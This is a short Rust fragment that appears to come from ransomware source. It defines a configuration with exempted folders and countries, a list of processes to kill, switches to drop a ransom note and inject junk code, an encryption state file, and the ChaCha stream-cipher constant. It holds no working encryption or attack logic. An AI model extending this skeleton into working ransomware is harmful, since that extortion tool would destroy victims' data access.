struct Config {
    exempted_folders: Vec<String>,
    exempt_countries: Vec<String>,
    kill_processes_list: Vec<String>,
    drop_ransom_note: bool,
    inject_junk_code: bool,
}
const STATE_FILE: &str = "enc_state";
const SIGMA: &str = "expand 32-byte k";
